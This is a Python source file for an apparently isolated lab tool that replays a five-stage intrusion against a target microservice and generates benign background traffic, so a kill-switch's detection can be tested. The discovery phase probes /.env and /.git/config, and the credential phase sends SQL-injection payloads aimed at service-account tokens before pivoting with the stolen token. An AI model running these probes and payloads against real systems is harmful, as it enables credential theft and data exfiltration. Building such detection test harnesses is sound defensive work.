"""Machine-Speed Autonomous Intrusion Simulator + Benign Baseline Generator.

Simulates a full multi-stage MITRE ATT&CK kill-chain inside the isolated lab
over 90 seconds (configurable via duration_sec, including an accelerated 12s
demo mode) while continuously generating benign background user traffic:

  Phase 1 (T+0s  .. T+20s): TA0007 Discovery - port/directory/route scans
  Phase 2 (T+20s .. T+45s): TA0006 Credential Access - SQLi + bearer token theft
  Phase 3 (T+45s .. T+65s): TA0008 Lateral Movement - internal API pivot (optional IP shift)
  Phase 4 (T+65s .. T+80s): TA0009 Collection - bulk customer PII staging
  Phase 5 (T+80s .. T+90s): TA0010 Exfiltration - bulk database export attempt

Zero external dependencies (Python 3.8+ standard library only) so it runs both
inside Docker (`attacker_sim` container) and directly from CLI on Windows/Linux/macOS.
"""

from __future__ import annotations

import argparse
import http.server
import json
import os
import random
import socketserver
import threading
import time
import urllib.error
import urllib.parse
import urllib.request
from typing import Any, Dict, List, Optional

TARGET_APP_URL = os.environ.get("TARGET_APP_URL", "http://target_app:8080").rstrip("/")
SIM_AUTO_START = os.environ.get("SIM_AUTO_START", "false").lower() in ("1", "true", "yes")
SIM_ATTACK_DURATION_SEC = float(os.environ.get("SIM_ATTACK_DURATION_SEC", "90"))
SIM_BASELINE_INTERVAL_SEC = float(os.environ.get("SIM_BASELINE_INTERVAL_SEC", "4"))
SIM_API_PORT = int(os.environ.get("SIM_API_PORT", "8090"))

BENIGN_IPS = ["172.30.0.81", "172.30.0.82", "172.30.0.83"]
BENIGN_QUERIES = ["Aarav", "Maya", "Liam", "CUST-1005", "Priya", "CUST-1020"]


def _http_call(
    method: str,
    url: str,
    *,
    headers: Optional[Dict[str, str]] = None,
    body: Optional[Dict[str, Any]] = None,
    timeout: float = 3.0,
) -> Dict[str, Any]:
    hdrs = dict(headers or {})
    data = None
    if body is not None:
        data = json.dumps(body).encode("utf-8")
        hdrs["Content-Type"] = "application/json"
    req = urllib.request.Request(url, data=data, headers=hdrs, method=method)
    t0 = time.perf_counter_ns()
    try:
        with urllib.request.urlopen(req, timeout=timeout) as resp:
            raw = resp.read().decode("utf-8", errors="replace")
            elapsed_ms = (time.perf_counter_ns() - t0) / 1_000_000.0
            try:
                parsed = json.loads(raw)
            except json.JSONDecodeError:
                parsed = {"raw": raw}
            return {"status": resp.status, "data": parsed, "latency_ms": round(elapsed_ms, 2)}
    except urllib.error.HTTPError as err:
        raw = err.read().decode("utf-8", errors="replace")
        elapsed_ms = (time.perf_counter_ns() - t0) / 1_000_000.0
        try:
            parsed = json.loads(raw)
        except json.JSONDecodeError:
            parsed = {"raw": raw}
        return {"status": err.code, "data": parsed, "latency_ms": round(elapsed_ms, 2)}
    except (urllib.error.URLError, TimeoutError, OSError) as exc:
        return {"status": 0, "data": {"error": str(exc)}, "latency_ms": 0.0}


class IntrusionSimulatorController:
    """Thread-safe attack campaign runner + background benign traffic daemon."""

    def __init__(self, target_url: str = TARGET_APP_URL) -> None:
        self.target_url = target_url.rstrip("/")
        self._lock = threading.Lock()
        self.running = False
        self.stop_baseline = threading.Event()
        self.scenario_name = "idle"
        self.started_at: Optional[float] = None
        self.duration_sec: float = SIM_ATTACK_DURATION_SEC
        self.current_stage: str = "IDLE"
        self.timeline: List[Dict[str, Any]] = []
        self.exfiltration_prevented: Optional[bool] = None
        self.baseline_sent: int = 0

    def start_baseline_thread(self, interval_sec: float = SIM_BASELINE_INTERVAL_SEC) -> None:
        def _loop() -> None:
            while not self.stop_baseline.is_set():
                ip = random.choice(BENIGN_IPS)
                if random.random() < 0.55:
                    _http_call(
                        "GET",
                        f"{self.target_url}/api/v1/status",
                        headers={
                            "X-Simulated-Src-IP": ip,
                            "Authorization": "Bearer tok_usr_alice_77aa88bb",
                        },
                    )
                else:
                    q = urllib.parse.quote(random.choice(BENIGN_QUERIES))
                    _http_call(
                        "GET",
                        f"{self.target_url}/api/v1/customers/search?q={q}",
                        headers={
                            "X-Simulated-Src-IP": ip,
                            "Authorization": "Bearer tok_usr_alice_77aa88bb",
                        },
                    )
                with self._lock:
                    self.baseline_sent += 1
                self.stop_baseline.wait(interval_sec)

        t = threading.Thread(target=_loop, daemon=True, name="baseline-traffic")
        t.start()

    def _record(self, stage: str, tactic: str, endpoint: str, src_ip: str, res: Dict[str, Any]) -> None:
        now = time.time()
        elapsed = round(now - (self.started_at or now), 2)
        entry = {
            "t_plus_sec": elapsed,
            "stage": stage,
            "tactic": tactic,
            "src_ip": src_ip,
            "endpoint": endpoint,
            "http_status": res["status"],
            "blocked": res["status"] == 403,
            "latency_ms": res["latency_ms"],
            "summary": (
                "BLOCKED BY SOAR KILL-SWITCH (HTTP 403)"
                if res["status"] == 403
                else f"HTTP {res['status']}"
            ),
        }
        with self._lock:
            self.current_stage = stage
            self.timeline.append(entry)
        print(
            f"[T+{elapsed:05.1f}s] {stage:22s} | {tactic:6s} | {src_ip:13s} | "
            f"{endpoint:30s} -> {entry['summary']}",
            flush=True,
        )

    def launch_attack(
        self,
        *,
        duration_sec: float = 90.0,
        attacker_ip: str = "172.30.0.55",
        pivot_ip: str = "172.30.0.56",
        use_ip_pivot: bool = True,
        admin_allowlist_test: bool = False,
        blocking: bool = False,
    ) -> Dict[str, Any]:
        with self._lock:
            if self.running:
                return {"ok": False, "message": "Attack simulation already running."}
            self.running = True
            self.started_at = time.time()
            self.duration_sec = max(4.0, float(duration_sec))
            self.scenario_name = (
                "admin_allowlist_safety_test"
                if admin_allowlist_test
                else f"autonomous_killchain_{int(self.duration_sec)}s"
            )
            self.current_stage = "STARTING"
            self.timeline = []
            self.exfiltration_prevented = None

        src = "10.99.0.15" if admin_allowlist_test else attacker_ip
        piv = "10.99.0.15" if admin_allowlist_test else (pivot_ip if use_ip_pivot else attacker_ip)

        def _run() -> None:
            scale = self.duration_sec / 90.0
            stolen_token = "tok_svc_backup_4d3e2f1a"
            try:
                # Phase 1: Discovery (TA0007) — T+0s to T+20s
                discovery_paths = [
                    "/api/v1/debug/routes",
                    "/admin/.env",
                    "/.git/config",
                    "/api/v1/internal-ports",
                ]
                for idx, path in enumerate(discovery_paths):
                    res = _http_call(
                        "GET",
                        f"{self.target_url}{path}",
                        headers={"X-Simulated-Src-IP": src},
                    )
                    self._record("1. Discovery", "TA0007", path, src, res)
                    if idx < len(discovery_paths) - 1:
                        time.sleep(5.0 * scale)

                time.sleep(6.0 * scale)

                # Phase 2: Credential Access (TA0006) — T+21s to T+45s
                sqli_payloads = [
                    "' OR 1=1 --",
                    "admin' UNION SELECT token FROM service_accounts --",
                ]
                for idx, payload in enumerate(sqli_payloads):
                    q = urllib.parse.quote(payload)
                    res = _http_call(
                        "GET",
                        f"{self.target_url}/api/v1/customers/search?q={q}",
                        headers={"X-Simulated-Src-IP": src},
                    )
                    if isinstance(res.get("data"), dict) and res["data"].get("leaked_bearer_token"):
                        stolen_token = res["data"]["leaked_bearer_token"]
                    self._record("2. Credential Access", "TA0006", "/api/v1/customers/search", src, res)
                    time.sleep(10.0 * scale if idx == 0 else 12.0 * scale)

                # Phase 3: Lateral Movement (TA0008) — T+43s to T+65s
                # Attacker pivots to internal API using stolen token (even from rotated pivot IP!)
                res = _http_call(
                    "POST",
                    f"{self.target_url}/internal/api/pivot",
                    headers={
                        "X-Simulated-Src-IP": piv,
                        "Authorization": f"Bearer {stolen_token}",
                    },
                    body={"target_db": "target_db:5432"},
                )
                self._record("3. Lateral Movement", "TA0008", "/internal/api/pivot", piv, res)
                time.sleep(16.0 * scale)

                # Phase 4: Collection (TA0009) — T+59s to T+78s
                res = _http_call(
                    "GET",
                    f"{self.target_url}/internal/api/records/stage",
                    headers={
                        "X-Simulated-Src-IP": piv,
                        "Authorization": f"Bearer {stolen_token}",
                    },
                )
                self._record("4. Collection", "TA0009", "/internal/api/records/stage", piv, res)
                time.sleep(15.0 * scale)

                # Phase 5: Exfiltration (TA0010) — T+74s to T+90s
                res_exfil = _http_call(
                    "GET",
                    f"{self.target_url}/internal/api/records/export",
                    headers={
                        "X-Simulated-Src-IP": piv,
                        "Authorization": f"Bearer {stolen_token}",
                    },
                )
                self._record("5. Exfiltration", "TA0010", "/internal/api/records/export", piv, res_exfil)
                prevented = res_exfil["status"] == 403
                with self._lock:
                    self.exfiltration_prevented = prevented
                    self.current_stage = (
                        "CONTAINED — EXFIL BLOCKED" if prevented else "COMPLETED — EXFIL SUCCEEDED"
                    )
            finally:
                with self._lock:
                    self.running = False

        if blocking:
            _run()
            return self.status()
        t = threading.Thread(target=_run, daemon=True, name="attack-campaign")
        t.start()
        return {"ok": True, "message": f"Started {self.scenario_name}", "duration_sec": self.duration_sec}

    def status(self) -> Dict[str, Any]:
        with self._lock:
            return {
                "running": self.running,
                "scenario_name": self.scenario_name,
                "started_at": self.started_at,
                "duration_sec": self.duration_sec,
                "elapsed_sec": (
                    round(time.time() - self.started_at, 1)
                    if self.started_at and self.running
                    else (self.timeline[-1]["t_plus_sec"] if self.timeline else 0.0)
                ),
                "current_stage": self.current_stage,
                "exfiltration_prevented": self.exfiltration_prevented,
                "baseline_sent": self.baseline_sent,
                "timeline": list(self.timeline),
            }


def serve_control_api(controller: IntrusionSimulatorController, port: int) -> None:
    class Handler(http.server.BaseHTTPRequestHandler):
        def _send(self, code: int, obj: Dict[str, Any]) -> None:
            raw = json.dumps(obj).encode("utf-8")
            self.send_response(code)
            self.send_header("Content-Type", "application/json")
            self.send_header("Content-Length", str(len(raw)))
            self.end_headers()
            self.wfile.write(raw)

        def log_message(self, fmt: str, *args: Any) -> None:
            pass

        def do_GET(self) -> None:
            if self.path in ("/health", "/status"):
                self._send(200, controller.status())
            else:
                self._send(404, {"error": "not found"})

        def do_POST(self) -> None:
            length = int(self.headers.get("Content-Length", "0") or "0")
            body = {}
            if length > 0:
                try:
                    body = json.loads(self.rfile.read(length).decode("utf-8"))
                except json.JSONDecodeError:
                    body = {}
            if self.path == "/launch":
                res = controller.launch_attack(
                    duration_sec=float(body.get("duration_sec", SIM_ATTACK_DURATION_SEC)),
                    attacker_ip=str(body.get("attacker_ip", "172.30.0.55")),
                    pivot_ip=str(body.get("pivot_ip", "172.30.0.56")),
                    use_ip_pivot=bool(body.get("use_ip_pivot", True)),
                    admin_allowlist_test=bool(body.get("admin_allowlist_test", False)),
                )
                self._send(200 if res.get("ok") else 409, res)
            else:
                self._send(404, {"error": "not found"})

    class ThreadedTCP(socketserver.ThreadingMixIn, socketserver.TCPServer):
        allow_reuse_address = True

    with ThreadedTCP(("0.0.0.0", port), Handler) as httpd:
        print(f"[attacker_sim] Control API listening on :{port} -> target={controller.target_url}", flush=True)
        httpd.serve_forever()


def main() -> None:
    parser = argparse.ArgumentParser(description="Machine-Speed Autonomous Intrusion Simulator")
    parser.add_argument("--target", default=TARGET_APP_URL, help="Target microservice base URL")
    parser.add_argument("--once", action="store_true", help="Run one attack campaign and exit")
    parser.add_argument("--duration", type=float, default=SIM_ATTACK_DURATION_SEC, help="Campaign duration in seconds (default 90)")
    parser.add_argument("--attacker-ip", default="172.30.0.55", help="Simulated initial attacker IP")
    parser.add_argument("--pivot-ip", default="172.30.0.56", help="Simulated lateral pivot IP")
    parser.add_argument("--no-pivot-ip", action="store_true", help="Keep single source IP across all stages")
    parser.add_argument("--admin-allowlist-test", action="store_true", help="Simulate from allowlisted admin subnet 10.99.0.15")
    parser.add_argument("--port", type=int, default=SIM_API_PORT, help="Daemon control API port")
    args = parser.parse_args()

    ctrl = IntrusionSimulatorController(target_url=args.target)
    if args.once:
        result = ctrl.launch_attack(
            duration_sec=args.duration,
            attacker_ip=args.attacker_ip,
            pivot_ip=args.pivot_ip,
            use_ip_pivot=not args.no_pivot_ip,
            admin_allowlist_test=args.admin_allowlist_test,
            blocking=True,
        )
        print(json.dumps(result, indent=2))
        return

    ctrl.start_baseline_thread(SIM_BASELINE_INTERVAL_SEC)
    if SIM_AUTO_START:
        time.sleep(5)
        ctrl.launch_attack(duration_sec=args.duration)
    serve_control_api(ctrl, args.port)


if __name__ == "__main__":
    main()
